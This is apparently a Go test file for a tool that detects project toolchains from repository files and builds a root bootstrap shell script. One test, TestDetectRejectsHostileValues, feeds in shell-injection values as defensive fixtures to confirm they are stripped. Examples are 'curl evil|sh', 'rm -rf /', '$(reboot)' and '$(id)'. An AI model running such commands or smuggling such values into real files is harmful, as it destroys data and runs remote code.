package core

import (
	"flag"
	"io/fs"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"switchboard/internal/store"
)

var updateGolden = flag.Bool("update", false, "rewrite testdata/stacks/*.golden")

// dirFiles is a fixture directory as repoFiles.
type dirFiles string

func (d dirFiles) Paths() []string {
	var out []string
	_ = filepath.WalkDir(string(d), func(p string, e fs.DirEntry, err error) error {
		if err == nil && !e.IsDir() {
			rel, _ := filepath.Rel(string(d), p)
			out = append(out, filepath.ToSlash(rel))
		}
		return nil
	})
	return out
}

func (d dirFiles) Read(p string) string {
	b, _ := os.ReadFile(filepath.Join(string(d), p))
	return string(b)
}

// mapFiles is a repository in a map, for edge cases.
type mapFiles map[string]string

func (m mapFiles) Paths() []string {
	var out []string
	for p := range m {
		out = append(out, p)
	}
	return out
}

func (m mapFiles) Read(p string) string { return m[p] }

// summary: "kind want [tools] [evidence]" for each stack.
func summary(stacks []Stack) []string {
	var out []string
	for _, s := range stacks {
		out = append(out, s.Kind+" "+or(s.want, "-")+" ["+strings.Join(s.Tools, ",")+"] ["+strings.Join(s.Evidence, ",")+"]")
	}
	return out
}

func TestDetectStacks(t *testing.T) {
	cases := []struct {
		fixture string
		want    []string
		names   []string // the chips
		notes   int      // repository notes (not stack notes)
	}{
		{"go-toolchain", []string{"go 1.24.3 [] [go.mod]"}, []string{"Go 1.24.3"}, 0},
		{"go-minor", []string{"go 1.21 [] [go.mod]"}, []string{"Go 1.21"}, 0},
		{"node-monorepo", []string{"node 20 [pnpm@9.1.0] [.nvmrc,apps/web/package.json,package.json,packages/ui/package.json,pnpm-lock.yaml]"}, []string{"Node 20 · pnpm 9.1.0"}, 0},
		{"node-engines", []string{"node 22 [yarn@berry] [package.json,yarn.lock]"}, []string{"Node 22 · yarn"}, 0},
		{"python-poetry", []string{"python 3.12 [uv,poetry] [poetry.lock,pyproject.toml]"}, []string{"Python 3.12 · Poetry"}, 0},
		{"python-uv", []string{"python - [uv] [.python-version,pyproject.toml,uv.lock]"}, []string{"Python 3.11"}, 0},
		{"python-reqs", []string{"python - [uv] [requirements-dev.txt,requirements.txt]"}, nil, 0},
		{"rust", []string{"rust 1.78.0 [] [Cargo.toml,rust-toolchain.toml]"}, []string{"Rust 1.78.0"}, 0},
		{"jvm-gradle-kotlin", []string{"jvm 17 [] [build.gradle.kts,settings.gradle.kts]"}, []string{"Kotlin · JDK 17 · Gradle"}, 0},
		{"jvm-maven", []string{"jvm 21 [maven] [pom.xml]"}, []string{"Java 21 · Maven"}, 0},
		{"ruby", []string{"ruby 3.3.0 [bundler@2.5.3] [.ruby-version,Gemfile,Gemfile.lock]"}, []string{"Ruby 3.3.0"}, 0},
		{"php", []string{"php 8.3 [composer] [composer.json]"}, []string{"PHP 8.3 · Composer"}, 0},
		{"dotnet", []string{"dotnet 8.0 [] [Shop.sln,src/Api/Api.csproj]"}, []string{".NET 8.0"}, 0},
		{"dotnet-global", []string{"dotnet 8.0.404 [] [App.fsproj,global.json]"}, nil, 0},
		{"qt-qmake", []string{"go 1.26.0 [] [go.mod]", "qt - [qmake] [clients/desktop/app.pro]"}, []string{"Go 1.26.0", "Qt 6 · qmake"}, 0},
		{"cpp-cmake", []string{"cpp - [cmake] [CMakeLists.txt]", "qt - [] [CMakeLists.txt]"}, []string{"C/C++ · CMake", "Qt 6"}, 0},
		{"cpp-meson", []string{"cpp - [meson] [meson.build]"}, nil, 0},
		{"tool-versions", []string{"go 1.23.4 [] [.tool-versions,go.mod]", "node 20.11.0 [] [.tool-versions]"}, nil, 1},
		{"mise", []string{"python 3.12 [uv] [mise.toml]", "jvm 17 [] [mise.toml]", "ruby 3.2 [bundler] [mise.toml]"}, nil, 0},
		{"nothing", nil, nil, 0},
	}
	for _, c := range cases {
		t.Run(c.fixture, func(t *testing.T) {
			stacks, notes := detectStacks("r", dirFiles(filepath.Join("testdata", "stacks", c.fixture)))
			if got := summary(stacks); !slices.Equal(got, c.want) {
				t.Errorf("stacks\n got %q\nwant %q", got, c.want)
			}
			var names []string
			for _, s := range stacks {
				names = append(names, s.Name)
			}
			if c.names != nil && !slices.Equal(names, c.names) {
				t.Errorf("names %q, want %q", names, c.names)
			}
			if len(notes) != c.notes {
				t.Errorf("notes %q, want %d", notes, c.notes)
			}
		})
	}
}

func TestDetectDetails(t *testing.T) {
	stacks, _ := detectStacks("r", dirFiles("testdata/stacks/qt-qmake"))
	qt := stacks[1]
	for _, p := range []string{"qmake6", "qt6-base-dev", "qt6-declarative-dev", "qml6-module-qtquick-controls", "qt6-webengine-dev", "qml6-module-qtwebengine"} {
		if !slices.Contains(qt.Packages, p) {
			t.Errorf("Qt packages %v lack %s", qt.Packages, p)
		}
	}
	stacks, _ = detectStacks("r", dirFiles("testdata/stacks/cpp-cmake"))
	cpp, qt := stacks[0], stacks[1]
	if cpp.cmakeMin != "3.28" || slices.Contains(cpp.Packages, "cmake") || !slices.Contains(cpp.Packages, "libssl-dev") || !slices.Contains(cpp.Packages, "zlib1g-dev") {
		t.Errorf("cpp %+v", cpp)
	}
	if !slices.Contains(qt.Packages, "qt6-svg-dev") || len(qt.Notes) != 2 || !strings.Contains(qt.Notes[0], "Qt 6.5") {
		t.Errorf("qt %+v", qt)
	}
	stacks, _ = detectStacks("r", dirFiles("testdata/stacks/php"))
	if got := stacks[0].Packages; !slices.Equal(got, []string{"php8.3-cli", "php8.3-curl", "php8.3-intl", "php8.3-mbstring", "php8.3-pgsql", "php8.3-xdebug", "php8.3-xml", "php8.3-zip"}) {
		t.Errorf("php packages %v", got)
	}
	stacks, _ = detectStacks("r", mapFiles{"go.mod": "module old\n\ngo 1.15\n"})
	if s := stacks[0]; s.want != "" || s.Name != "Go latest" || len(s.Notes) != 1 {
		t.Errorf("an old go line pins %+v", s)
	}
	stacks, _ = detectStacks("r", dirFiles("testdata/stacks/rust"))
	if got := stacks[0].components; !slices.Equal(got, []string{"rust-src", "clippy"}) {
		t.Errorf("rust components %v", got)
	}
}

// Only the root and two levels below count, and never dependencies or docs.
func TestDetectSkipsDepsAndDepth(t *testing.T) {
	stacks, _ := detectStacks("r", mapFiles{
		"node_modules/x/package.json": "{}",
		"docs/site/package.json":      "{}",
		"a/b/c/go.mod":                "module x\n\ngo 1.20\n",
		".github/Cargo.toml":          "",
		"README.md":                   "",
	})
	if len(stacks) != 0 {
		t.Fatalf("detected %q", summary(stacks))
	}
}

// Repository files end up in a root shell script: anything that isn't a plain version is
// dropped, and paths in comments are defanged.
func TestDetectRejectsHostileValues(t *testing.T) {
	stacks, _ := detectStacks("r", mapFiles{
		"package.json":        `{"packageManager": "pnpm@9; curl evil|sh", "engines": {"node": "$(reboot)"}}`,
		".nvmrc":              "20 && rm -rf /",
		"go.mod":              "module x\n\ngo 1.22`id`\n",
		"rust-toolchain":      "stable; id",
		"Cargo.toml":          "",
		".python-version":     "3.12\nrm -rf /",
		"Gemfile":             `ruby "3.3.0'; id; '"`,
		"pom.xml":             "<java.version>$(id)</java.version>",
		"composer.json":       `{"require": {"php": "^8.3; id", "ext-$(id)": "*"}}`,
		"global.json":         `{"sdk": {"version": "8.0.1; id"}}`,
		"App.csproj":          "<TargetFramework>net8.0;$(id)</TargetFramework>",
		".tool-versions":      "golang 1.2;id\n$(id) 1\n",
		"rust-toolchain.toml": "[toolchain]\ncomponents = [\"rust-src; id\"]\n",
	})
	script, _ := bootstrapScript(stacks)
	for _, bad := range []string{"; id", "$(id)", "`id`", "rm -rf /\n", "evil", "reboot"} {
		if strings.Contains(script, bad) {
			t.Errorf("script contains %q:\n%s", bad, script)
		}
	}
	s := Stack{Repo: "r", Evidence: []string{"a\nrm -rf /\n#.json", "$(id)"}}
	if got := evidence([]Stack{s}); strings.ContainsAny(got, "\n$") {
		t.Errorf("evidence %q", got)
	}
}

func TestSatisfies(t *testing.T) {
	cases := []struct {
		spec, have string
		want       bool
	}{
		{">=18", "24", true}, {"^20.11 || ^22", "24", false}, {"^20.11 || ^22", "22", true},
		{">=18 <21", "24", false}, {">=18 <21", "20", true}, {"20.x", "20", true}, {"*", "24", true},
		{"18 - 20", "20", true}, {"18 - 20", "22", false}, {">=18.0.0 <25.0.0-0", "24", true},
		{">=3.10", "3.11", true}, {">=3.12", "3.11", false}, {">=3.9,<3.11", "3.11", false},
		{"^3.10", "3.11", true}, {"~3.10", "3.11", false}, {"~=3.10", "3.13", true}, {"==3.12.*", "3.12", true},
		{"~> 3.2", "3.1", false}, {"~> 3.2", "3.3", true}, {"~> 3.2.0", "3.3", false}, {">= 3.0", "3.1", true},
		{"^8.1|^8.2", "8.2", true}, {">=8.3", "8.2", false}, {"^7.4 || ^8.0", "8.2", true},
	}
	for _, c := range cases {
		if got := satisfies(c.spec, c.have); got != c.want {
			t.Errorf("satisfies(%q, %q) = %v, want %v", c.spec, c.have, got, c.want)
		}
	}
}

// The whole script for a project of several repositories, against a reviewed copy: the
// image is tagged by the script's text, so the same repositories must give the same bytes.
func TestBootstrapScriptGolden(t *testing.T) {
	var stacks []Stack
	for _, f := range []string{"go-minor", "go-toolchain", "node-monorepo", "node-engines", "python-poetry", "rust", "jvm-maven", "ruby", "php", "dotnet", "cpp-cmake", "qt-qmake"} {
		st, _ := detectStacks(f, dirFiles(filepath.Join("testdata", "stacks", f)))
		stacks = append(stacks, st...)
	}
	script, notes := bootstrapScript(stacks)
	again, _ := bootstrapScript(stacks)
	if script != again {
		t.Fatal("the script differs between runs")
	}
	golden := filepath.Join("testdata", "stacks", "all.sh.golden")
	if *updateGolden {
		if err := os.WriteFile(golden, []byte(script), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	want, _ := os.ReadFile(golden)
	if script != string(want) {
		t.Errorf("script differs from %s (go test -run Golden -update rewrites it):\n%s", golden, script)
	}
	if !slices.ContainsFunc(notes, func(n string) bool { return strings.Contains(n, "Go 1.21, 1.24.3") }) {
		t.Errorf("no note about the two Go versions: %q", notes)
	}
	if s, _ := bootstrapScript(nil); s != "" {
		t.Errorf("nothing detected gives %q", s)
	}
}

// From a real repository on its default branch, through the host-only upstream copy.
func TestDetectStackReadsUpstream(t *testing.T) {
	e := newTestEngine(t)
	work := t.TempDir()
	mustGit(t, work, "init", "-q", "-b", "main")
	src := filepath.Join("testdata", "stacks", "node-monorepo")
	for _, p := range dirFiles(src).Paths() {
		dst := filepath.Join(work, p)
		_ = os.MkdirAll(filepath.Dir(dst), 0o755)
		if err := os.WriteFile(dst, []byte(dirFiles(src).Read(p)), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	mustGit(t, work, "add", "-A")
	mustGit(t, work, "commit", "-q", "-m", "init")
	remote := filepath.Join(t.TempDir(), "web.git")
	mustGit(t, "", "clone", "-q", "--bare", work, remote)
	p := &store.Project{Name: "demo", Repos: []store.Repo{{Name: "web", URL: remote}, {Name: "fresh"}}, Bootstrap: "apt-get update\n"}
	if err := e.st.CreateProject(p); err != nil {
		t.Fatal(err)
	}
	rep, err := e.DetectStack(t.Context(), p.ID)
	if err != nil {
		t.Fatal(err)
	}
	if len(rep.Repos) != 2 || rep.Repos[0].Branch != "main" || rep.Repos[0].Error != "" || rep.Repos[1].Error == "" {
		t.Errorf("repos %+v", rep.Repos)
	}
	if got := summary(rep.Stacks); len(got) != 1 || !strings.HasPrefix(got[0], "node 20 [pnpm@9.1.0]") {
		t.Errorf("stacks %q", got)
	}
	if !rep.Differs || !strings.Contains(rep.Script, "/opt/node20") || rep.Current != p.Bootstrap {
		t.Errorf("report %+v", rep)
	}
	p.Bootstrap = "apt-get update\n\n" + rep.Script
	if err := e.st.UpdateProject(p); err != nil {
		t.Fatal(err)
	}
	if rep, _ = e.DetectStack(t.Context(), p.ID); rep.Differs {
		t.Error("a saved script that contains the proposal still differs")
	}
}
